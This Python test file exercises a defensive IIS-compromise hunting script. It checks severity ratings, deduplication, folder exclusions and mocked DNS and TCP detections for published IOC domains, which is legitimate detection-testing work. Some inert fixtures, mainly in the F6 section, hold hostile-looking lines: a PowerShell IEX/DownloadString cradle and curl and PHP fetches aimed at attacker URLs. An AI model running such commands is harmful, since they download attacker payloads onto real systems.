#!/usr/bin/env python3
"""Alert-flood hardening tests for H13 in response/Hunt-NemesIISCompromise.ps1. Inert synthetic text files only.
Usage: python3 test_hunt_alertflood.py --pwsh /path/to/pwsh --kit <repo root> [--baseline-script <1e618b6 script>]
"""
import argparse, json, os, subprocess, tempfile

ap = argparse.ArgumentParser()
ap.add_argument('--pwsh', required=True)
ap.add_argument('--kit', required=True)
ap.add_argument('--baseline-script')
a = ap.parse_args()
NEW = os.path.join(a.kit, 'response/Hunt-NemesIISCompromise.ps1')
CSV = os.path.join(a.kit, 'detections/iocs/nemesiis_iocs_curated.csv')
W = tempfile.mkdtemp(prefix='hunt-alertflood-test-')
res = []; fails = 0
def rec(name, ok, detail=''):
    global fails
    fails += (not ok); res.append(ok); print(('PASS' if ok else 'FAIL'), name, ('-> ' + detail) if detail else '')
def mk(path, data):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, 'w') as f: f.write(data)
    return path

def run(script, root, label, extra=()):
    out = os.path.join(W + '-reports', 'out-' + label)
    args = [a.pwsh, '-NoProfile', '-File', script, '-OutputDir', out, '-IocCsv', CSV, '-ExtraRoot', root, '-SkipLogScan'] + list(extra)
    p = subprocess.run(args, capture_output=True, text=True)
    j = json.load(open(os.path.join(out, 'nemesiis-hunt.json')))
    return p.returncode, j
def h13(j, check_sub=None):
    return [f for f in j['Findings'] if f['Id'] == 'H13' and (check_sub is None or check_sub in f['Check'])]
TEXT = 'text mentions a published IOC domain or URL'
def text_for(j, ind):
    return [f for f in h13(j, TEXT) if f['Evidence'].startswith(ind + ':')]
def ev(fs): return ' | '.join(f"{f['Severity']} {f['Check']} {f['Evidence']}" for f in fs)

# ---------- F1 severity: text mentions are Medium; file-name matches stay High
s1 = os.path.join(W, 'sev')
mk(f'{s1}/mention.txt', 'INERT log line: GET http://i.jiancai008.com/sys/iis.exe from client\n')
mk(f'{s1}/sihosts.exe', 'INERT name-only fixture\n')
c1, j1 = run(NEW, s1, 'sev')
t1 = text_for(j1, 'i.jiancai008.com/sys/iis.exe')
rec('F1 domain/URL text mention is Medium, not High', len(t1) >= 1 and all(f['Severity'] == 'Medium' for f in t1) and not [f for f in h13(j1) if f['Severity'] == 'High' and 'text' in f['Check']], ev(h13(j1)))
nm = [f for f in h13(j1, 'IOC file name') if f['Evidence'].split(' (')[0].endswith('/sihosts.exe')]
rec('F1 file-name match stays High', len(nm) == 1 and nm[0]['Severity'] == 'High', ev(nm))
rec('F1 text-only root does not raise the exit code by itself (name match still makes it non-zero)', c1 in (1, 2), f'exit {c1}')
s1b = os.path.join(W, 'sevtext')
mk(f'{s1b}/mention.txt', 'INERT: x.trustx.cc/iispost.php\n')
c1b, j1b = run(NEW, s1b, 'sevtext')
rec('F1 a root with only text mentions exits 0 (no High/Critical from text)', c1b == 0 and len(text_for(j1b, 'x.trustx.cc/iispost.php')) == 1, f'exit {c1b}; ' + ev(h13(j1b)))
src = open(NEW, encoding='utf-8').read()
rec("F1 DNS cache hits are reported High in the script (Windows-only check, not runnable on Linux)", "$dnsSev = if ($DnsCacheAsMedium) { 'Medium' } else { 'High' }" in src and "'H13' $dnsSev 'Published IOC domain in the local DNS resolver cache'" in src)
rec("F1 process command-line hits stay High in the script (Windows-only check)", "'H13' 'High' 'Running process command line contains a published IOC domain'" in src)
rec("F1 live TCP connection check reports High in the script (Windows-only check)", "'H13' 'High' 'Live TCP connection to an address the DNS cache maps to a published IOC domain'" in src)

# ---------- F2 dedup: repeated hits on one indicator collapse into one finding with count and first/last path:line
s2 = os.path.join(W, 'dedup')
mk(f'{s2}/a_first.txt', 'INERT nothing here\nftp.jiancai008.com lookup\n')
mk(f'{s2}/b_mid.log', 'x ftp.jiancai008.com\nx ftp.jiancai008.com again\n')
mk(f'{s2}/c_last.txt', 'INERT\n\n\nftp.jiancai008.com\n')
c2, j2 = run(NEW, s2, 'dedup')
t2 = text_for(j2, 'ftp.jiancai008.com')
e2 = t2[0]['Evidence'] if t2 else ''
rec('F2 one finding for ftp.jiancai008.com across 3 files', len(t2) == 1, ev(text_for(j2, 'ftp.jiancai008.com')) + ' || all text: ' + ev(h13(j2, TEXT)))
rec('F2 count is 4', '4 occurrence(s)' in e2, e2)
rec('F2 first place is a_first.txt:2', f'first {s2}/a_first.txt:2' in e2, e2)
rec('F2 last place is c_last.txt:4', f'last {s2}/c_last.txt:4' in e2, e2)

# ---------- F3 whole-domain matching on DNS label boundaries
s3 = os.path.join(W, 'dom')
mk(f'{s3}/look1.txt', 'INERT notwatchtowr.com\n')
mk(f'{s3}/look2.txt', 'INERT watchtowr.com.evil.tld\n')
mk(f'{s3}/look3.txt', 'INERT watchtowrXcom and xwatchtowr.com and watchtowr.community\n')
mk(f'{s3}/look4.txt', 'INERT watchtowr.com-evil.net and watchtowr.com_x\n')
mk(f'{s3}/apex.txt', 'INERT see watchtowr.com for details.\n')
mk(f'{s3}/fqdn.txt', 'INERT watchtowr.com.\n')
mk(f'{s3}/sub.txt', 'INERT https://a.watchtowr.com/research\n')
c3, j3 = run(NEW, s3, 'dom')
t3 = text_for(j3, 'watchtowr.com')
e3 = t3[0]['Evidence'] if t3 else ''
for n in ['look1.txt', 'look2.txt', 'look3.txt', 'look4.txt']:
    one = os.path.join(W, 'dom-' + n); mk(os.path.join(one, n), open(f'{s3}/{n}').read())
    c3l, j3l = run(NEW, one, 'dom-' + n)
    rec(f'F3 look-alike not matched: {n}', len(text_for(j3l, 'watchtowr.com')) == 0, ev(h13(j3l, TEXT)))
rec('F3 apex watchtowr.com matched', '/apex.txt:1' in e3, e3)
one = os.path.join(W, 'dom-fqdn'); mk(os.path.join(one, 'fqdn.txt'), open(f'{s3}/fqdn.txt').read())
c3f, j3f = run(NEW, one, 'dom-fqdn')
rec('F3 trailing-dot FQDN watchtowr.com. matched (checked on its own)', len(text_for(j3f, 'watchtowr.com')) == 1 and '/fqdn.txt:1' in text_for(j3f, 'watchtowr.com')[0]['Evidence'], ev(h13(j3f, TEXT)))

rec('F3 subdomain a.watchtowr.com matched (kit policy: IOC domain and its subdomains)', '/sub.txt:1' in e3, e3)
rec('F3 exactly 3 occurrences (apex, fqdn, subdomain)', '3 occurrence(s)' in e3, e3)

# ---------- F4 default exclusions and overrides
s4 = os.path.join(W, 'excl')
mk(f'{s4}/docs/report.txt', 'INERT write-up quoting i.jiancai008.com/sys/iis.exe\n')
mk(f'{s4}/threat-intel/feed.txt', 'INERT feed listing x.trustx.cc\n')
mk(f'{s4}/iocs/list.txt', 'INERT list with ftp.jiancai008.com\n')
mk(f'{s4}/docs/sihosts.exe', 'INERT name-only fixture inside docs\n')
mk(f'{s4}/app/notes.txt', 'INERT normal folder with i.jiancai008.com/sys/iis.exe\n')
c4, j4 = run(NEW, s4, 'excl')
allt4 = ev(h13(j4, TEXT))
rec('F4 default: docs/ threat-intel/ iocs/ text not scanned', not any(x in allt4 for x in ['/docs/', '/threat-intel/', '/iocs/']), allt4)
rec('F4 file-name match inside docs/ is still reported High (exclusions apply to the text scan only)', len([f for f in h13(j4, 'IOC file name') if '/docs/sihosts.exe' in f['Evidence'] and f['Severity'] == 'High']) == 1, ev(h13(j4, 'IOC file name')))
rec('F4 default: file in normal folder still flagged', '/app/notes.txt:1' in allt4, allt4)
c4b, j4b = run(NEW, s4, 'excl-nodefault', ['-H13NoDefaultExclusions'])
allt4b = ev(h13(j4b, TEXT))
rec('F4 -H13NoDefaultExclusions scans docs/ threat-intel/ iocs/', all(x in allt4b for x in ['/docs/', '/threat-intel/', '/iocs/']), allt4b)
c4c, j4c = run(NEW, s4, 'excl-include', ['-H13IncludeDir', f'{s4}/docs'])
allt4c = ev(h13(j4c, TEXT))
rec('F4 -H13IncludeDir docs scans docs/ but threat-intel/ stays excluded', '/docs/' in allt4c and '/threat-intel/' not in allt4c, allt4c)
c4d, j4d = run(NEW, s4, 'excl-add', ['-H13ExcludeDir', f'{s4}/app'])
allt4d = ev(h13(j4d, TEXT))
rec('F4 -H13ExcludeDir app skips app/', '/app/' not in allt4d, allt4d)
kit_hits = [f for f in h13(j4, TEXT)]
rec('F4 kit folder itself is excluded (no kit rule/IOC file reported)', not any(os.path.abspath(a.kit) in f['Evidence'] for f in kit_hits), allt4)

# ---------- F5 flood probe: 500 mentions of one IOC in one file -> exactly one Medium finding, count 500
s5 = os.path.join(W, 'flood')
mk(f'{s5}/flood.log', ''.join(f'line {i}: GET /x?u=http://i.jiancai008.com/sys/iis.exe\n' for i in range(1, 501)))
c5, j5 = run(NEW, s5, 'flood')
t5 = h13(j5, TEXT)
u5 = text_for(j5, 'i.jiancai008.com/sys/iis.exe')
e5 = u5[0]['Evidence'] if u5 else ''
high5 = [f for f in j5['Findings'] if f['Severity'] in ('High', 'Critical') and f['Id'] == 'H13']
rec('F5 flood: exactly one finding for the URL indicator', len(u5) == 1, ev(t5))
rec('F5 flood: that finding is Medium', len(u5) == 1 and u5[0]['Severity'] == 'Medium', ev(u5))
rec('F5 flood: count 500', '500 occurrence(s)' in e5, e5)
rec('F5 flood: first flood.log:1 and last flood.log:500', f'first {s5}/flood.log:1;' in e5 and f'last {s5}/flood.log:500' in e5, e5)
rec('F5 flood: no H13 High/Critical findings and exit 0', not high5 and c5 == 0, f'exit {c5}; ' + ev(high5))
rec('F5 flood: total H13 text findings equals number of distinct indicators (URL + its domain)', len(t5) == len({f['Evidence'].split(':')[0] for f in t5}) and len(t5) <= 2, ev(t5))
if a.baseline_script:
    c5b, j5b = run(a.baseline_script, s5, 'flood-baseline')
    old = [f for f in h13(j5b) if f['Severity'] == 'High']
    rec('F5 baseline (1e618b6) behaviour recorded for comparison', True, f'exit {c5b}; H13 High findings {len(old)}; H13 findings total {len(h13(j5b))}')


# ---------- F6 exclusion evasion: scripts/executables/web.config inside default-excluded folders are still text-scanned, at High
s6 = os.path.join(W, 'evade')
mk(f'{s6}/docs/drop.ps1', 'INERT: IEX (New-Object Net.WebClient).DownloadString("http://i.jiancai008.com/sys/iis.exe")\n')
mk(f'{s6}/docs/drop.bat', 'INERT curl http://x.trustx.cc/iispost.php\n')
mk(f'{s6}/threat-intel/web.config', 'INERT <add value="http://ftp.jiancai008.com/x" />\n')
mk(f'{s6}/ioc/payload.php', 'INERT <?php file_get_contents("http://i.zhzy999.net/sys/iis.exe"); ?>\n')
with open(f'{s6}/docs/drop.dll', 'wb') as fh:
    fh.write(b'MZ\x00\x00INERT\x00' + 'http://x.trustx.cc/sys/iis.exe'.encode('utf-16-le') + b'\x00\x00' + b'i.jiancai008.com/sys/iis.exe\x00')
mk(f'{s6}/docs/writeup.txt', 'INERT write-up quoting i.jiancai008.com/sys/iis.exe\n')
mk(f'{s6}/docs/report.md', 'INERT report quoting x.trustx.cc\n')
mk(f'{s6}/docs/LogFiles/u_ex261214.log', 'INERT log line with x.trustx.cc/iispost.php\n')
mk(f'{s6}/app/ok.txt', 'INERT normal txt with ftp.jiancai008.com\n')
c6, j6 = run(NEW, s6, 'evade')
HI = 'Script or executable in a default-excluded folder contains a published IOC domain or URL'
hi6 = h13(j6, HI)
def cov_files(j, prefix):
    out = set()
    for c in j['Coverage']:
        if c['Id'] == 'H13' and c['Area'].startswith(prefix):
            out.update(x for x in c['Status'].split(' | ') if x)
    return out
hi_files = cov_files(j6, 'Text-hit files (High, excluded-folder scripts) for ')
med_files = cov_files(j6, 'Text-hit files for ')
for rel in ['docs/drop.ps1', 'docs/drop.bat', 'threat-intel/web.config', 'ioc/payload.php', 'docs/drop.dll']:
    rec(f'F6 payload in excluded folder still text-scanned at High: {rel}', f'{s6}/{rel}' in hi_files and any(f['Severity'] == 'High' for f in hi6), f'high files: {sorted(hi_files)}')
rec('F6 document .txt in docs/ still skipped', f'{s6}/docs/writeup.txt' not in hi_files and f'{s6}/docs/writeup.txt' not in med_files, f'medium files: {sorted(med_files)}')
rec('F6 document .md in docs/ still skipped (md is not text-scanned anywhere)', f'{s6}/docs/report.md' not in hi_files and f'{s6}/docs/report.md' not in med_files, f'medium files: {sorted(med_files)}')
rec('F6 log file under docs/LogFiles is still text-scanned (Medium)', f'{s6}/docs/LogFiles/u_ex261214.log' in med_files, f'medium files: {sorted(med_files)}')
rec('F6 normal .txt outside excluded folders stays Medium', f'{s6}/app/ok.txt' in med_files and f'{s6}/app/ok.txt' not in hi_files)
rec('F6 High findings from excluded-folder scripts make exit non-zero', c6 in (1, 2) and len(hi6) >= 1, f'exit {c6}; ' + ev(hi6))
c6b, j6b = run(NEW, s6, 'evade-add', ['-H13ExcludeDir', f'{s6}/docs'])
hi6b = cov_files(j6b, 'Text-hit files (High, excluded-folder scripts) for '); med6b = cov_files(j6b, 'Text-hit files for ')
rec('F6 -H13ExcludeDir skips every file type in that folder (user choice)', not any(p.startswith(f'{s6}/docs/') for p in hi6b | med6b), f'{sorted(hi6b | med6b)}')

# ---------- F7 DNS cache -> TCP connections (mocked Windows cmdlets on Linux) and -DnsCacheAsMedium
mock = os.path.join(W, 'mock_dns_tcp.ps1')
with open(mock, 'w') as fh:
    fh.write("""param([string]$Script, [string]$Out, [string]$Csv, [string]$Root, [switch]$AsMedium)
function global:Get-DnsClientCache {
    [pscustomobject]@{ Entry = 'i.jiancai008.com'; Data = '203.0.113.10' }
    [pscustomobject]@{ Entry = 'cdn.example.net'; Data = 'i.jiancai008.com' }
    [pscustomobject]@{ Entry = 'www.example.org'; Data = '203.0.113.200' }
}
function global:Get-NetTCPConnection {
    [pscustomobject]@{ LocalAddress='10.0.0.5'; LocalPort=50001; RemoteAddress='203.0.113.10'; RemotePort=443; State='Established'; OwningProcess=111 }
    [pscustomobject]@{ LocalAddress='10.0.0.5'; LocalPort=50002; RemoteAddress='203.0.113.10'; RemotePort=443; State='Established'; OwningProcess=112 }
    [pscustomobject]@{ LocalAddress='10.0.0.5'; LocalPort=50003; RemoteAddress='203.0.113.10'; RemotePort=443; State='TimeWait'; OwningProcess=111 }
    [pscustomobject]@{ LocalAddress='10.0.0.5'; LocalPort=50004; RemoteAddress='203.0.113.10'; RemotePort=80; State='TimeWait'; OwningProcess=111 }
    [pscustomobject]@{ LocalAddress='10.0.0.5'; LocalPort=50005; RemoteAddress='203.0.113.10'; RemotePort=80; State='CloseWait'; OwningProcess=113 }
    [pscustomobject]@{ LocalAddress='10.0.0.5'; LocalPort=50006; RemoteAddress='203.0.113.200'; RemotePort=443; State='Established'; OwningProcess=114 }
}
$p = @{ OutputDir = $Out; IocCsv = $Csv; ExtraRoot = $Root; SkipLogScan = $true }
if ($AsMedium) { $p['DnsCacheAsMedium'] = $true }
& $Script @p | Out-Null
""")
s7 = os.path.join(W, 'dnstcp'); mk(f'{s7}/plain.txt', 'INERT nothing\n')
def run_mock(label, as_medium=False):
    out = os.path.join(W + '-reports', 'out-' + label)
    args = [a.pwsh, '-NoProfile', '-File', mock, '-Script', NEW, '-Out', out, '-Csv', CSV, '-Root', s7] + (['-AsMedium'] if as_medium else [])
    p = subprocess.run(args, capture_output=True, text=True)
    return p.returncode, json.load(open(os.path.join(out, 'nemesiis-hunt.json'))), (p.stdout + p.stderr)
c7, j7, o7 = run_mock('dnstcp')
dns7 = h13(j7, 'DNS resolver cache')
live7 = h13(j7, 'Live TCP connection')
closed7 = h13(j7, 'Closed or closing TCP connection')
cov7 = ' | '.join(c['Area'] + ': ' + c['Status'] for c in j7['Coverage'] if c['Id'] == 'H13')
mocked = any('DNS resolver cache entries checked' in c['Area'] for c in j7['Coverage'] if c['Id'] == 'H13')
rec('F7 mock cmdlets were used (DNS cache checked)', mocked, cov7 + ' ' + o7[-300:])
rec('F7 DNS cache hit is High by default', len(dns7) == 1 and dns7[0]['Severity'] == 'High', ev(dns7))
rec('F7 Established connections to one remote IP:port collapse into one High finding with count', len(live7) == 1 and live7[0]['Severity'] == 'High' and '203.0.113.10:443' in live7[0]['Evidence'] and '3 connection(s), 2 established' in live7[0]['Evidence'], ev(live7))
rec('F7 TimeWait/CloseWait-only remote IP:port pair is Medium, one finding', len(closed7) == 1 and closed7[0]['Severity'] == 'Medium' and '203.0.113.10:80' in closed7[0]['Evidence'] and '2 connection(s), none established' in closed7[0]['Evidence'], ev(closed7))
rec('F7 unrelated established connection not reported', not any('203.0.113.200' in f['Evidence'] for f in live7 + closed7))
rec('F7 TCP findings carry the shared CDN false-High note', len(live7 + closed7) > 0 and all('shared CDN/hosting IPs can cause false Highs' in f['Evidence'] for f in live7 + closed7))
c7b, j7b, o7b = run_mock('dnstcp-medium', as_medium=True)
dns7b = h13(j7b, 'DNS resolver cache')
rec('F7 -DnsCacheAsMedium reports DNS cache hit as Medium', len(dns7b) == 1 and dns7b[0]['Severity'] == 'Medium', ev(dns7b))
rec('F7 -DnsCacheAsMedium leaves Established TCP finding High', len(h13(j7b, 'Live TCP connection')) == 1 and h13(j7b, 'Live TCP connection')[0]['Severity'] == 'High', ev(h13(j7b, 'Live TCP connection')))
src7 = open(NEW, encoding='utf-8').read()
rec('F7 code notes shared CDN/hosting false Highs', 'shared CDN or shared hosting IP' in src7)

print(f'\nALERTFLOOD TESTS: {len(res)} checks, {len(res)-fails} passed, {fails} failed')
print('work dir:', W)
raise SystemExit(1 if fails else 0)
